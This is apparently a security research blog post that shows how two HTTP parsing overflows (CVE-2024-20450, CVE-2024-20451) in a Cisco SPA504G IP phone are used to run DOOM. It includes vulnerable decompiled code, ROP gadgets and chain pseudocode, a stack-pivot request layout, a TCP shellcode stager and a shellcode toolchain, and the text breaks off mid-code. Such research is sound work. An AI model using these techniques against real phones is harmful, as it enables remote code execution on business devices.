## Introduction

In this blog we're going to describe our process for discovering, and using a HTTP remote code execution vulnerability (plus a few extra tricks) to run DOOM on a Cisco SPA504G. Running the game requires no firmware re-flashing or physical access to the device.

## *TL;DR;* Action shot

<video controls playsinline preload="metadata" width="640" style="max-width: 100%">
  <source src="{{ '/assets/doom/demo.mp4' | relative_url }}" type="video/mp4">
</video>

This post contains the following sections:

  - Introducing the [SPA504G](#spa504g-ip-phone)
  - Key vulnerabilities ([CVE-2024-20450](#cve-2024-20450) and [CVE-2024-20451](#cve-2024-20451))
  - Discovering [debugging](#debugging) interfaces
  - [Exploitation](#exploitation)
  - [DOOM!](#doom)

Lets introduce the star of the show.

## SPA504G IP Phone

The Cisco SPA504G IP Phone is part of Cisco's SPA500 series of IP Phones which is designed for small to medium-sized businesses. It is a MIPS based device running on the Texas Instruments TNETV1057.

<img src="{{ '/assets/doom/cisco-spa504g-ip-phone.jpg' | relative_url }}" width="300" />

All of the bugs referenced in this blog post are part of the HTTP parsing stack. The HTTP stack is used in a number of places on the device but the one we will focus on, as it is the easiest to access and comprehend, is the Configuration Utility - that looks something like this:

<img src="{{ '/assets/doom/config_util.png' | relative_url }}" width="1000" />

This utility, as the name suggests, is used to configure and manage a device from the LAN. This utility needs to parse and process HTTP requests and, therefore, becomes our attack vector for the HTTP parser vulnerabilities.

Okay, lets start by talking through the main vulnerability: **CVE-2024-20450**.

## CVE-2024-20450

As discussed above, CVE-2024-20450 can be found in the device's HTTP stack. `HTTPD` is the task that handles HTTP message processing and the entry point for incoming HTTP messages is `httpd_handle_request`.

But before talking about the bug we need to discuss how the device splits string data into tokens, as it is important to the vulnerability.

### Tokenizer

The `httpd_handle_request` function starts by performing the initialization of some HTTP objects and something known as the tokenizer. The tokenizer is an object used to help parse the incoming HTTP message stream. As the name suggests it will break the stream down into "tokens". Simply put, it will use a set of delimiters (collectively called a symbol table) to split the incoming stream.

In one of the `HTTPD` init functions (`http_parser_create`) we can see the creation of the tokenizer object:

```c
tokenizer_init(parser->tokenizer, netstrm, parser->token_current_string, 0x800);
tokenizer_set_symbol_table(parser->tokenizer,":=\n?\",");
```

Where:

```c
tokenizer_init(tokenizer *t_ptr,strstream *str_stream, char *token_buffer, uint max_token_length);
```

We can see that the tokenizer has been given a max token length of `0x800`. This will be important later.

Lets move on to the vulnerability.

### Vulnerability

Within the `httpd_handle_request` function, after we finish the initialization, we call `http_parser_parse_header`.

#### `http_parser_parse_header`

This, as the name suggests, is responsible for the parsing of the incoming HTTP message's headers. The function takes the parser object we just created, and a bitfield of supported headers.

This function eventually calls `header_parse_fields`, which will loop around a list of supported headers and `stricmp` against those headers until it finds a match. Once a match is found the attached header's handler function is called.

#### Authentication

The vulnerability lies in the handler of the `Authorization` or `WWW-Authenticate` HTTP headers. Both of these headers call into the same function: `header_parse_auth`.

The function can be seen below:

```c
int header_parse_auth(httpd_parser *parser) {
  uint uVar1;
  int uVar2;
  int iVar2;
  
  uVar1 = tokenizer_next_token(parser->tokenizer);
  uVar2 = -1;
  if (uVar1 == L':') {
    uVar1 = tokenizer_next_token(parser->tokenizer);
    uVar2 = -1;

    // 0x157 == Return code for a whitespace match
    if (uVar1 == 0x157) { 
      // [...]
      iVar2 = stricmp(parser->tokenizer->cur_token_string,"digest");
      if (iVar2 == 0) {
        uVar2 = header_parse_auth_digest(parser);
      }
      else {
        iVar2 = stricmp(parser->tokenizer->cur_token_string,"basic");
        if (iVar2 == 0) {
          uVar2 = header_parse_auth_basic(parser);
        }
        else {
          tokenizer_skip_to(parser->tokenizer,s__001ec760);
          tokenizer_next_token(parser->tokenizer);
          uVar2 = 0;
        }
      }
    }
  }
  return uVar2;
}
```

Summarising, this function is looking for the following token format:

    ": basic"

or

    ": digest"

As the header is formatted like so:

    Authorization: <auth-scheme> <authorization-parameters>

Where:

    <auth-scheme> == "basic"|"digest"

Depending on the matched auth-scheme, we call into `header_parse_auth_digest` or `header_parse_auth_basic`. Both of these functions have the same vulnerability, so we will focus on `header_parse_auth_basic` as it is a more concise example.

#### `header_parse_auth_basic`

The start of the function looks like this:

```c
int header_parse_auth_basic(httpd_parser *parser) {
  uint uVar1;
  tokenizer *t_ptr;
  char stack_string_0xff [256];
  // [...]

  t_ptr = parser->tokenizer;
  // [...]

  do {
    uVar1 = tokenizer_next_token(t_ptr); // [1]
    if (uVar1 == L'\n') {
      return -1;
    }
  } while (uVar1 != 0x157);
  strcpy(stack_string_0xff,t_ptr->cur_token_string); // [2]
// [...]
```

The function starts by reading a token until a whitespace character is encountered (this will cause `tokenizer_next_token` to return `0x157`). This can be seen at `[1]`.

This is then immediately followed by a `strcpy` straight into a stack buffer. As we have seen the tokenizer has a max token string length of `0x800` bytes. As the `stack_string_0xff` stack buffer is `0x100` bytes long, we can achieve a buffer overwrite of up to `0x700` bytes.

As the firmware has not been compiled with any stack canaries, we can overflow the buffer into the saved registers which were pushed onto the stack by the caller. This results in code redirection when the `$ra` register is restored as the function returns. This bug can therefore be used to achieve **remote arbitrary code execution.**

Next, we'll talk about **CVE-2024-20451**.

## CVE-2024-20451

CVE-2024-20451 is also a vulnerability in the HTTP stack, more specifically in the parsing of the `Host` header. The parsing logic can be found in the function `header_parse_host`.

There is a lack of validation in the copying of the `Host` header string into a global called `g_host`.

This can be seen in the following code:

```c
strncpy(g_host,request->tokenizer->token_string,0xff);  // [1]
while (TVar1 = tokenizer_next_token(request->tokenizer), TVar1 != 10) {
    strcat(g_host,request->tokenizer->token_string); // [2]
}
```

> Note that the `g_host` buffer is `0xff` bytes in length.

The initial `strncpy` occurs at `[1]` with a maximum length. This is then followed by a completely unrestricted number of calls to an unsafe `strcat` at `[2]`!

In this instance, the `tokenizer` breaks down tokens based off whitespace-like delimiters. This means all we need to do is provide a `Host` header with a large number space separated string values and we'll overflow the `g_host` buffer!

When considering the impact of this bug, we noted that there wasn't much control data stored after the `g_host` buffer that might be of interest when corrupted; though it does contain some constants, as we'll see in the exploitation section of part two.

With that said, we're going rely on this vulnerability during exploitation as a means to store a lot of attacker controlled data at a known address. We're going to turn `g_host` into our own personal "heap".

## Debugging

Before we move on to talk about exploitation techniques and shellcode development toolchains, we want to take a moment to discuss the debugging functionality of the SPA504G.

> None of the content in this section is required to understand the rest of the blog post. Therefore feel free to skip to the [Exploitation](#exploitation) section below if this doesn't interest you.

### UART

The first thing that stood out when opening up the device was the row of pin headers in the bottom left side of the board.

<img src="{{ '/assets/doom/debugging/spa504g_uart_location.png' | relative_url }}" width="500" />

Our immediate thought when seeing something like this is that it might be UART, and through a tiny bit of exploration with a multimeter we were able to confirm the pinout:

<img src="{{ '/assets/doom/debugging/spa504g_uart_pinout.jpg' | relative_url }}" width="500" />

Connecting this up to a very simple FT232 USB UART Board gives us the ability to receive UART output from the device:

<img src="{{ '/assets/doom/ft232.jpg' | relative_url }}" width="300" />

With the following serial settings:

    +3.3 V
    9600 baud
    flow control disabled

We receive something similar to the following:

    Booting...
    Attached TCP/IP interface to dummy unit 254
    Attaching network interface lo0... done.

    Adding 8763 symbols for standalone.
    CPU: TI TNETV1057 Communication Processor.  Processor #0.
    Memory Size: 0xffe000.  BSP version 7.2.7.20.


            ========================================================
            Board           : TI TNETV1057 Communication Processor
            SOC             : Titan, ChipId: 0x7, Version: 2
            Cache           : Write-Back, Write-Allocate
            PSP Version     : 7.2.7.20
            Type            : BasePSP 7.2.7.20 Patch
            PSPWIZ Version  : 0.5
            MIPS freq       : 87500000 Hz,
            System Freq     : 87500000->  Hz,
            VBUS freq       : 81250000 Hz
            BasePSP mode    : Routing
            ========================================================
    Model no: 2
    appCreate: autoBootLevel=2
    MXP environment is created.
    About to create Idle Task
    About to create Measurement Task
    Idle Measurement Tasks created
    Panic button enabled
    Heartbeat started
    Creating Golden Gateway application...
    Creating fs:/tmp 3145728
    Decompress app module.... done
    appmodule len=2642000
    Creating fs:/DR 16384
    /DR created
    decompress constdat successfully:520624
    flash_init . . .
      -- flash_raw_init . . .
      -- flash_fstr_init . . .
      -- flash_fsm_init . . .
      -- flash_license_init . . .
      -- flash_fpar_init . . .
      -- flash_custom_init . . .
      -- flash_fprv_init . . .
      -- flash_dhcp_prov_init . . .
    flash_init done

This UART debugging interface also gives access to the VxWorks' terminal, which allows for a number of useful operations and was crucial in the debugging of the exploit and payloads.

The console was useful, but clunky; so we searched for something with a little bit more power.

### JTAG

Other interesting elements of the circuit board were the two banks of (albeit headless) pins:

<img src="{{ '/assets/doom/debugging/spa504g_jtag_location.png' | relative_url }}" width="500" />

If we zoom in we can see two banks, J2 on the left and J5 on the right.

<img src="{{ '/assets/doom/debugging/jtag_zoom.png' | relative_url }}" width="200" />

After some open source research, and some very basic hardware hacking, it was apparent that J2 conforms to the specification of something known as [EJTAG](https://en.wikipedia.org/wiki/JTAG#Common_extensions) (a MIPS extension of JTAG) which mapped to the following layout:

<img src="{{ '/assets/doom/debugging/ejtag.png' | relative_url }}" width="200" />

> J5 is not EJTAG and follows a completely [different specification](https://www.segger.com/products/debug-probes/j-link/accessories/adapters/14-pin-ti-adapter/). We believe, at the time of writing, that it may be used to debug the DSP chip.

J2 can be debugged with some expensive debuggers, but it is also compatible with OpenOCD and a Raspberry Pi. As we have *many* RPis lying around, this is what we opted for.

After *a lot* of trial and error with OpenOCD configs and pin layouts, we were able to get this working and debug an active device using GDB.

## Exploitation

In this section we're going to discuss how we reach the point of uploading and executing arbitrary shellcode payloads. Our ultimate goal is to force the device to read and execute shellcode sent over the network.

This involves:

- A ROP Chain
- Stack pivot (with CVE-2024-20451)
- TCP Upgrade

### ROP Chain

We'd like to start out by saying the ROP chain is complete overkill, the device does not have any form of DEP, therefore a classic 90's exploit of jumping-to-a-blob-of-shellcode-on-the-stack would work.

However, we thought it might be more exciting to set ourselves the challenge of writing a ROP chain that opens a UDP port, reads in data over the network, and executes it.

Below is the high level logic we need represented in C:

```c
struct sockaddr* addr;
// [...]
int fd = socket(AF_INET,SOCK_DGRAM,0);
bind(fd, addr, sizeof(addr));
recv(fd, buffer, len, flags);

// Jump to buffer
((void (*)(void *))buffer)();
```

Now as anyone that's written a ROP chain will understand, this is a lot of logic to implement, so lets simplify it.

Luckily there is a function in the device's firmware called `TP_openUdpSocket` that takes the port in the second argument. This performs both the socket creation and binding, meaning we can simplify the chain's logic to:

```c
uint32_t port = 0x4242;

int fd = TP_OpenUDPSocket(..., port)
recv(fd, buffer, len, flags=0);
((void (*)(void *))buffer)();
```

Much better!

Now instead of diving into every ROP gadget (which would get old very quickly) we will demonstrate a couple of them, and then abstract the gadgets to "primitives".

Below is a gadget that allows us to load an arbitrary value into the first argument register (`$a0`):

    lw $a0, 0x10($sp); // [1]
    move $v0, $zero;
    lw $ra, 0x1c($sp);
    lw $s0, 0x18($sp); 
    jr $ra; 
    _addiu $sp, $sp, 0x20;

> **NOTE**: For anyone that isn't familiar with the *horror* that is MIPS, `_addiu` is the `addiu` instruction in the "branch delay slot". The TL;DR; is this means even though `_addiu` is listed after the `jr` instruction it will still execute before the jump takes place.

>     jr $ra; 
>     _addiu $sp, $sp, 0x20;
>
> Can be interpreted as:
>
>     addiu $sp, $sp, 0x20;
>     jr $ra; 

`[1]` is the line we want, the rest are essentially "side effects", and can be ignored, provided they don't ruin our state in some other way. The gadget will load our value into the first argument and continue our chain.

Below is some python-looking pseudo code that represents a high level overview of the ROP chain

```c
// fd = TP_OpenUDPSocket(..., port=0x4242)
LoadSecondArg(0x41410000 ^ PORT)
FunctionCall(get_addr("TP_OpenUDPSocket"))
SaveReturn(RET_FD_ADDR) // (Saves the function return register value to a provided memory address)

// recv(fd, buffer=SHELLCODE_SPACE, len=0x0fffffff, flags=0);
ClearFourthArg()
ReadToFirstArg(RET_FD_ADDR) // Loads from a provided memory address into $a0
LoadSecondArg(SHELLCODE_SPACE)
LoadThirdArg(0x0fffffff)
FunctionCall(get_addr("recv"))          

// jmp to buf
FunctionCall(SHELLCODE_SPACE)
```

The above payload will allow us to pipe shellcode over the network and have it execute on the device. However, through the development of this chain it became apparent that we did not have enough stack space and therefore we needed a stack pivot primitive.

### Stack Pivot (and CVE-2024-20451)

When we trigger the exploit we have limited stack space. For some architectural reason ROP gadgets in MIPS seem to absorb stack space like nothing else, so we're going to need to stack pivot!

For extra points, we're going to use CVE-2024-20451 (overflowing `g_host`) to write our second-stage ROP chain into memory at a known location. The presence of a large, attacker controlled buffer at a known address will allow us to overwrite the `$sp` with the address of that buffer (pivoting the stack) and continue our ROP chain execution with all the space we're ever going to need.

In this section we're going to describe our stack-pivot, our use of CVE-2024-20451 to facilitate our stack pivot, and how we overcame some of the issues caused by this technique.

#### Stack pivot

The stack pivot, itself a ROP chain, is listed below (the key instructions have been pointed out):

```c
// Gadget #1 (Move into $fp)
lw $ra, 0x18($sp);
lw $fp, 0x1c($sp);      // <-----
jr $ra;
_addiu $sp, $sp, 0x20

// Gadget #2 (Move $fp into $sp)
move $sp, $fp;          // <-----
lw $ra, 0x14($sp);
lw $fp, 0x10($sp);
addiu $sp, $sp, 0x18;
jr $ra;
_nop
```

This is all good in theory, but in practice we found some issues we had to overcome.

#### `g_host` fix

After the `g_host` buffer are a number of string constants used by the HTTP process to parse incoming messages. One of the most important ones is the "basic" string, used by the vulnerable `header_parse_auth` function that contains CVE-2024-20450! This means that if we send a request containing a large ROP chain that overwrites the "basic" string we never end up calling the vulnerable code in the HTTP authentication logic (CVE-2024-20450) because the `stricmp`'s do not succeed. The important code from `header_parse_auth` is below:

```c
iVar2 = stricmp(parser->tokenizer->cur_token_string,"digest");
if (iVar2 == 0) {
    uVar2 = header_parse_auth_digest(parser);
}
else {
    iVar2 = stricmp(parser->tokenizer->cur_token_string,"basic"); // <-----
    if (iVar2 == 0) {
        header_parse_auth_basic
    }
    // [...]
}
```

This problem is visualized below:

<img src="{{ '/assets/doom/drawio/ghost.drawio.svg' | relative_url }}" width="500" />

This problem gets worse when you realise that you cannot include a null-byte in the ROP chain payload due to this vulnerability utilizing strings, as a null-byte would prematurely terminate any overflows, and the data after the null byte wouldn't be written :(.

So how do we fix this?

We'll assume that we'd like to restore the "basic" string, rather than rely on matching against our own ROP chain.

The key problem to solve is the fact that the null byte at the end of the "basic" string **will be written to the buffer**, resulting in the string operation terminating. So if, hypothetically, we were able to make two writes to this buffer we could overlay them to fix the "basic" string, whilst also writing data after that same string.

The process is visualized below:

<img src="{{ '/assets/doom/drawio/ghostfix.drawio.svg' | relative_url }}"/>

The first write includes some padding data (that will be overwritten) that will go right up until the end of the "basic" string, and then include the ROP chain data we want. The second write will include the ROP data ending with the "basic" string including the null byte that gets written in the correct location, repairing the constant.

> It should be noted that this technique only works because the "basic" string (luckily) falls in some of the ROP chain stack padding. Though with some effort, we could probably have engineered this condition.

But how do we perform the double write?

Well, it turns out the device will accept multiple copies of the same HTTP headers as it just iterates through all of the headers in turn. Therefore, we can just include two `Host` headers:

    GET / HTTP/1.1
    Host: <Pivot chain part #1>
    Host: <Pivot chain part #2>
    Authorization: basic: <PC overwrite payload>

Now that we've discussed how the ROP chain pivots, executes, and opens the UDP port, we need to talk quickly about how and why we upgrade to a TCP stager.

### TCP Upgrade

The "TCP Upgrade" is just a small stager used to upgrade the UDP shellcode listener to a full blown TCP socket. There are many reasons why you would want to do this, the main one being the issue of UDP's Max Transfer Unit (MTU). If the shellcode is sent in a single UDP packet, the MTU restricts the size of any shellcode payload. As we want to start doing quite elaborate things in our future payloads, this will not do.

Sending a payload similar to the code snippet below (with logging and error checking removed for brevity) we can circumvent the MTU issue while making the shellcode data transfer reliable:

```c
// This gives us 0xfa0 (4000) bytes to put the second stage into
#define SHELLCODE_DST 0xb4505000

int len, fd, in_fd, len_in;
uint8_t buffer[MAX_BUFFER_SIZE];
uint8_t* dst_address = (uint8_t *)SHELLCODE_DST;

struct sockaddr_in srv_addr, in_addr;

fd = (int)socket(AF_INET, SOCK_STREAM, 0); 

memset(&srv_addr, 0, sizeof(srv_addr));
srv_addr.family = AF_INET; 
srv_addr.port = PORT;
srv_addr.addr = 0x0;

bind(fd, &srv_addr, sizeof(srv_addr))
listen(fd, 1)

len_in = 0xffffffff;
in_fd = (int)accept(fd, &in_addr, &len_in); 

do {
    len = (int)read(in_fd, buffer, sizeof(buffer));
    memcpy(dst_address, buffer, len);
    dst_address += len;
} 
while (len != 0);

close(fd);

((void (*)(void)) SHELLCODE_DST)();
```

If we were executing in an environment with DEP, we'd also need to mark our `SHELLCODE_DST` as executable, however there's no need on this device.

Now were're at the point of being able to execute arbitrary shellcode on demand, but how do we create some compatible shellcode? The next section will go into some detail on how we convert arbitrary C into compatible shellcode blobs.

This next section discusses some low-level nuances of PIC on MIPS.

## SDK (Shellcode Development Kit)

At a high level, we'd like to take arbitrary C code and have it converted to a blob of shellcode we can just pipe to the device. This will involve using a cross-compilation toolchain and subsequently generating an ELF file where the target sections are sliced out to create a working blob of shellcode.

However, we have a couple of large challenges to overcome:

1.  POSIX functions
2.  Position Independence

Let's address these one by one.

### POSIX functions

> C code will make extensive use of POSIX and other standard library functions, where are these references going to come from?

Within the device's firmware is a file called `kosmos_ipp.st` which essentially acts as the device's "kernel". It exports implementations for all the POSIX functions anyone would need. We also know that this file will be at a hardcoded address in the firmware, so the function addresses will not change.

#### Library Import

Our first thought was to use this "library" in the build process like so:

    gcc -lkosmos_ipp [...]

In practice, linking against the actual binary throws this error:

    .symtab local symbol at index 4 (>= sh_info of 4)
    error adding symbols: bad value

After much experimentation we used a python library called [`lief`](https://lief.re/) to strip out the binaries `LOCAL` exports and got it to build!

However it turns out there are a few issues:

- This makes the shellcode huge (4MB). This is a problem due to the device's limited working memory.
- Static addresses aren't even right, they're offset by the static base address of `main` that we set in our build pipeline.

Because there is only so much time until the heat death of the universe to run through all the permutations of `gcc`'s build flags to find a solution to these issues, we opted to simplify things.

#### The "solution"

Using [`lief`](https://lief.re/), we can dump the addresses of `kosmos`'s exports.

In order to use the static address in place of a function call, we used the following macro:

```c
#define <name> ((void * (*)()) <addr>)
```

This return type of `void*` and the lack of argument types specified in the empty brackets essentially equates to being able to call the function with any number of arguments of arbitrary types. This means we don't need to know the function's signature ahead of time. It's a hack, but it makes our code simpler.

Below is an example of using this macro for the `malloc` function:

```c
#define malloc ((void * (*)()) 0x942e67e8)
```

We can then fill a header file with these macros and import it such that it can be used by the codebase, so when `malloc` is called by the code the static address `0x942e67e8` gets put in its place.

Okay on to the next issue.

### Position Independence

> Won't moving the shellcode to a different address break all the references to resources?

Yes, moving the shellcode around without compiling it with [position independence](https://en.wikipedia.org/wiki/Position-independent_code) will certainly break things. However that isn't all, the version of MIPS we're using requires some further sacrifices.

MIPS-II **does not** support relative PC addressing for it's PIC. Therefore, it falls back to having to use a global offset table.

This causes us a few problems. As the GOT is stored in a section at a static offset to our shellcode (in the `.text`), when we generate the shellcode we need to ensure this offset remains intact. At a high level, a simple way to do this is to calculate the distance between these offsets in the ELF, strip them out using `objcopy`, then pad the difference with zeros and concat the sections.

#### MIPS PIC

Okay, sure, but how does the code know where the GOT is in memory without reading from the `pc`?

Well, if we take a peek into ["System V Application Binary Interface MIPS RISC Processor Supplement, 3rd Edition"](https://refspecs.linuxfoundation.org/elf/mipsabi.pdf) at the section titled "Position–Independent Function Prologue" we can see how position independence works in MIPS.

It starts by stating:

> The virtual address of a called function is passed to the function in general register `$25`, hereafter referred to by its software name `t9`. All callers of position independent functions must place the address of the called function in `t9`.

Which is followed by:

> The offset between the start of a function and the global offset table is added to the virtual address of the function to derive the virtual address of the global offset table.

This value is maintained in the `gp` register throughout the function's execution.

Put simply, when calling a position independent function the caller needs to place the value of the callee in the register `t9`. This value in `t9` is then used to add a hardcoded relative offset to find the absolute address of the global offset table. This value is then placed in the register `gp`.

> **NOTE**: The placement of the target virtual function address in `t9` is often achieved by placing the function's address in `t9` and jumping to it:
>
>     lw t9,-32728(gp)
>     jalr t9

Below is some example assembly code that would perform this operation (Note: `_gp_disp` represents the offset between the function and the GOT):

    la gp, _gp_disp
    addu gp, gp, t9
    addiu sp, sp, –64
    sw gp, 32(sp)

As we're jumping to our shellcode from non-PI code we need to append a small number of instructions to ensure the `t9` register contains the address of our shellcode.

The following bash code generates the correct assembly prefix:

```bash
# This address needs to be +0x10 as to skip over the t9 prefix
SHELLCODE_BASE_ADDR="0xb4504070"
PREFIX_ASM_FILE_NAME="temp.pre"

asm () {
  echo "$1" > x.s
  gcc -static -nostdlib x.s -o x.o
  objcopy -j .text -O binary x.o $2
  rm x.s x.o
}

let "HIGH = $SHELLCODE_BASE_ADDR >> 0x10"
let "LOW = $SHELLCODE_BASE_ADDR & 0xffff"

asm_code="
    lui \$t9, $HIGH
    ori \$t9, \$t9, $LOW
    nop
    nop
"
asm "$asm_code" "$PREFIX_ASM_FILE_NAME"

# [...]

cat $PREFIX_ASM_FILE_NAME >> $OUT_BIN
```


## DOOM

Now that we have a toolchain to take arbitrary C and compile it down to shellcode, as well as a means for delivering and executing that shellcode, lets discuss the elements required to get DOOM running on the device.

### Doomgeneric

We used a library called [doomgeneric](https://github.com/ozkl/doomgeneric) to port DOOM to our target platform. It's a modification of the original DOOM source to make porting to new platforms easier.

The code exports the following functions that each unique platform needs to implement:

- `DG_Init`
- `DG_DrawFrame`
- `DG_SleepMs`
- `DG_GetTicksMs`
- `DG_GetKey`

In reality we found that we needed to do much more than just provide these functions. We needed the game to run more efficiently, and with fewer game files; but we'll get to that.

## RAM Limitations

This section documents the methods we used to increase the amount of working memory available to us on the device, and how we slimmed down the game files to fit into that working memory.

### WAD

DOOM distributes it's game files in the `.wad` file format. Standing for ["Where's All the Data?"](https://doomwiki.org/wiki/WAD), a `.wad` file consists of a number of named data "LUMPS" that contain game assets.

One of the most famous DOOM `.wad` files is [`DOOM1.wad`](https://doomwiki.org/wiki/DOOM1.WAD). It is a stripped down version of the original game but with only the first episode. This file totals around 4MBs in size. The device in question has a total of 16MBs of RAM, so this should be easy, right?

Well it would be, if we were prepared to go down the reflashing-of-the-firmware route. However, we want this to remain fully ephemeral so the user can just power cycle the device back to its original state.

Therefore, we have to work with what is already on the device.

The device's RAM ranges from `0x9400_0000` to `0x9500_0000`.

> The `0xbXXXX_XXXX` region of memory is a uncached mirrored version of the `0x9XXX_XXXX` memory region.

Below is a representation of the device's RAM layout at the time of execution:

<img src="{{ '/assets/doom/drawio/memory_map.svg' | relative_url }}" width="500" />

You can see there is not a lot of free space.

Using VxWork's console we can see how much free and allocated heap space we have at the time of execution:

    > memShow  
     status    bytes     blocks   avg block  max block
     ------ ---------- --------- ---------- ----------
    current
       free    5943120        24     247630    5889936
      alloc    5925808      5055       1172          -
    cumulative
      alloc   19369632      6535       2963          -

If we look in the free column (`5943120`) we can see we have about 5.7MB of free space, that sounds like plenty, right? Well this space needs to contain the entire `DOOM1.wad` as well as the working memory for the game itself (which was defaulted to 6MB in the `doomgeneric` repo). So the space quickly runs out.

Our first port of call is stripping down the `DOOM1.wad` file.

### `DOOM1.wad` slimming

We won't say too much about the [WAD file format](https://moddingwiki.shikadi.net/wiki/WAD_Format) here, as it's been extensively documented. At a high level a WAD is a container for data units known as "LUMPS".

Here, we're going to unpack a WAD and remove a number of unused LUMPS.

> An [online WAD viewer](https://jmickle66666666.github.io/wad-js/) can be used to easily view the LUMPS.

To keep things simple, we're limiting ourselves to the first level of the first episode ([E1M1](https://doom.fandom.com/wiki/E1M1:_Hangar_(Doom))) and not implementing sound. Therefore we can remove all the sprites that are not used in E1M1 and sound files.

For example, there are LUMPS called `HELP1` and `HELP2` (`HELP1` is ~100K!) which are large images displayed when the HELP option is selected. As we don't need to select the help option, these can be removed.

![]({{ '/assets/doom/HELP1.png' | relative_url }})

Through trial-and-error, while running DOOM locally on a Linux machine, a number of assets and sounds were removed

    WIMAP0
    CREDIT
    HELP1
    HELP2
    DEMO2
    DEMO3
    BOSS*

The game files for all the other levels could be removed as well. For each `E1M*` level there are:

    E1M*
    THINGS
    LINEDEFS
    SIDEDEFS
    VERTEXES
    SEGS
    SSECTORS
    NODES
    SECTORS
    REJECT
    BLOCKMAP

Alongside this, all sound LUMPS were removed:

    D_INTER
    D_VICTOR
    D_INTRO
    D_INTROA
    D_E1M1
    D_E1M2
    D_E1M3
    D_E1M4
    D_E1M5
    D_E1M6
    D_E1M7
    D_E1M8
    D_E1M9

Overall this allowed us to save around `1.9MB` of RAM:

    4.1M    ./doom1.wad
    2.2M    ./repacked.wad

The next few sections detail a number of small tricks used to save even more precious RAM, they are listed for posterity.

### Symbol unloading

Unloading all of the symbols VxWorks uses to operate ends up saving even more space.

This can be done with the following code:

```c
bool unload_symbols_func(char* name, int val, uint32_t type, int arg, uint16_t group) {
    int r;

    // Group seems to be the value that denotes which 
    // application the symbol is a part of. This logic 
    // crashes if we try to remove one of the kernel's symbols.    
    if (group != 0x0) {
        r = (int)symRemove(*symbolTable, name, type);
    }

    // Continue symEach
    return TRUE;
}

void unload_symbols() {
    printf("[*] Unloading symbols\n");
    symEach(*symbolTable, &unload_symbols_func, NULL);
}
```

### Tasks and Priority

Surprisingly, when we achieve code execution we also have other tasks running on the device.

> You can get a comprehensive list of currently running tasks by typing `i` in the UART serial console.

We want to kill most of them, they take up space, and there is a possibility that they're going to interfere with our gaming session.

Killing a task is very simple:

First we need the respective task id:

```c
int task_id = taskNameToId("AUDIO");
```

All we need to do now is call:

```c
taskDelete(task_id);
```

And according to the docs:

    [taskDelete] causes a specified task to cease to exist and deallocates the stack and WIND_TCB memory resources. 

We end up killing most of the tasks, but we do leave the following:

- `Kpad Thread` - The task used to interface with the keyboard
- `LIDD_FLUSH_TASK` - Flushes and writes to the screen
- `HTTPD` - Us!

And when debugging, we leave the following tasks alive:

- `tLogTask` - Gives us interesting debug logging messages
- `tShell` - The UART serial shell

There is also a matter of "task priority" but this will be discussed in the [Rendering](#rendering) section.

## WAD Uploading

Now that we have enough RAM, and a very slim WAD, how can we get the WAD file onto the device?

We can look to the upgrade process of the device for a neat solution.

When the device performs an upgrade it uses a temporary file system to store the upgrade files whilst they're downloaded. This is performed through the `ramfs_create` function provided by Cisco.

We can do something like:

```c
#define RAM_FS_SIZE 2300000 // 2.3MB

void map_fs_and_read_remote_wad() {

    void* ramfs_obj = malloc(0x200);
    ramfs_create(ramfs_obj, "/doom", RAM_FS_SIZE); 

    // Netcat the .wad file to the value defined in PORT
    read_remote_wad_file("/doom/doom1.wad");
}
```

Where `read_remote_wad_file` acts in a very similar way to the TCP stager but uses `fopen` and `read` to write to the new filesystem.

We have to do this every time the device is powered off, as this is a temporary filesystem that isn't retained in non-volatile memory.

## Rendering

At this stage we have a slimmed down WAD file that has been written to the device's memory, alongside this we've compiled `doomgeneric` using our `ShellDK` and have performed some of the required setup. It is now time to speak about rendering on the device's screen.

The SPA504G comes equipped with a Texas Instruments ST7565 screen. It is a monochrome 128x64 LCD screen with a backlight. This screen creates a couple of issues for the rendering of DOOM. The first is the lack of colour, we only have black or white and will have to perform some grayscale conversion on the screenbuffer. The next issue is the resolution, DOOM is seemingly hardcoded to support a minimum of a 320x200 screen, so again we're going to have to perform some scaling operations on the data.

This section will be formatted like so:

- Deep dive into SPA504G rendering
- Colour fix
- Resolution fix
- Results!

### ST7565 Driver

In order to make this as easy as possible, we're going to reuse as much of the logic present on the device as possible. You may remember when we killed unwanted tasks, we chose to save `LIDD_FLUSH_TASK`. (`LIDD` = "LCD Interface Display Driver"?.) This is a task that takes the framebuffer and writes it to the screen. In theory, all we need to do is write to the framebuffer and let the `LIDD` do it's job.

At a high level there are three buffers available in the global structure `lidd->lcd_canvas`.

We are calling them:

- `front_buffer`
- `inter_buffer`
- `backing_buffer`

Below is an image that summarises the screen draw process:

![]({{ '/assets/doom/drawio/framebuffer.drawio.svg' | relative_url }})

The idea of splitting the operation into two stages means that either side `lidd_flush` or `lidd_swap_buf` does not need to wait for the other, they can read and write independently.

Our job is easy, we just need to write to the `backing_buffer` and call `lidd_swap_buf` manually. But what are we writing?

Each of the three aforementioned buffers are `0x400` in size. If you work this back, this is exactly the height (`64`) multipled by the width (`128`) divided by `8`, which means that the array is a massive bitmap controlling if a pixel is on (1) or off (0).

To test this lets take a 1-bit image of the correct resolution and convert it to a screenbuffer array.

With the following image:

<img src="{{ '/assets/doom/doom_test.png' | relative_url }}" />

We get something like this (you'll have to trust us):

```c
byte SCREEN_BUFFER[] = {
